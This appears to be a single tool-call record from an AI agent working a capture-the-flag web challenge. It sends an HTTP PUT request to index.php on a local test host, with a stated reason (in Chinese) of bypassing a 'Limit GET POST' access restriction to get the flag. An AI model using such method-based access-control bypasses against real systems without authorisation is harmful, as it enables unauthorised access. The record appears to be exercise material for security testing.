# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 PUT 方法访问 index.php 绕过 Limit GET POST 限制获取 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":4000,"packet":"PUT /index.php HTTP/1.1\r\nHost: 127.0.0.1:32963\r\nUser-Agent: curl/7.64.0\r\nAccept: */*\r\nContent-Length: 0\r\n\r\n","save-packet":true,"timeout":10},"identifier":"put_index_bypass"}
```

